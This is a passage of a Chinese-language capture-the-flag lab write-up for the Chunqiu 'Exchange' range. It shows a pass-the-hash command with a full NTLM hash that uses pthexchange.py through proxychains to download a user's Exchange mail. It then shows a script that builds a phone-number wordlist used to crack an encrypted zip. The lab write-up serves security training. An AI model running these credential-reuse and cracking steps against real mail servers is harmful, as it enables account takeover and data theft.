flag04: flag{03c367e2-684f-41d2-9880-4545f0a92d98}

## flag03

刚刚导出哈希的时候拿到了Lumia用户的哈希，直接用pthExchange下载所有的邮件。[PTH_Exchange](https://github.com/Jumbo-WJB/PTH_Exchange)

```bash
proxychains python3 pthexchange.py --target https://172.22.3.9 --username "Lumia" --password "aad3b435b51404eeaad3b435b51404ee:862976f8b23c13529c2fb1428e710296" --action Download
```

![image-20250301211723676](./images/10.webp)

拿到两封邮件，一个有个secret.zip，另一个是一个csv文件，里面有名字和电话号。

这里还说用电话号码加密压缩包，所以提取出电话号码然后爆破zip就行了。

![image-20250301211705896](./images/11.webp)

让gpt写个代码

```python
import csv

# 读取 CSV 并提取电话号码
def extract_phone_numbers(csv_file):
    phone_numbers = []
    with open(csv_file, mode='r', encoding='utf-8') as file:
        reader = csv.reader(file)
        for row in reader:
            if len(row) >= 3:  # 确保行内至少有三列
                phone_numbers.append(row[2].strip())  # 提取第三列（索引2）
    return phone_numbers

# 将电话号码写入 pass.txt
def write_phones_to_file(phone_numbers, output_file="pass.txt"):
    with open(output_file, mode='w', encoding='utf-8') as file:
        for phone in phone_numbers:
            file.write(phone + "\n")

# 使用示例
csv_file = "item-1-phone lists.csv"  # 替换为你的文件名
phones = extract_phone_numbers(csv_file)
write_phones_to_file(phones)

print(f"提取的电话号码已保存到 pass.txt 文件中。")
```

拿到密码18763918468

![image-20250301212650967](./images/12.webp)

得到flag

![image-20250301212723535](./images/13.webp)

flag03: flag{cf0c753c-233f-4729-8984-0746ea5878b7}

参考文章

> [Exchange - 春秋云境 | h0ny’s blog](https://h0ny.github.io/posts/Exchange-%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83/)
>
> [【内网渗透】最保姆级的春秋云镜Exchange打靶笔记-CSDN博客](https://blog.csdn.net/uuzeray/article/details/141993713)
>
> [春秋云镜 Exchange Writeup - Boogiepop Doesn’t Laugh](https://boogipop.com/2024/03/19/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C%20Exchange%20Writeup/)
>
> [【WEB】Java JDBC反序列化 | 狼组安全团队公开知识库](https://wiki.wgpsec.org/knowledge/ctf/JDBC-Unserialize.html)
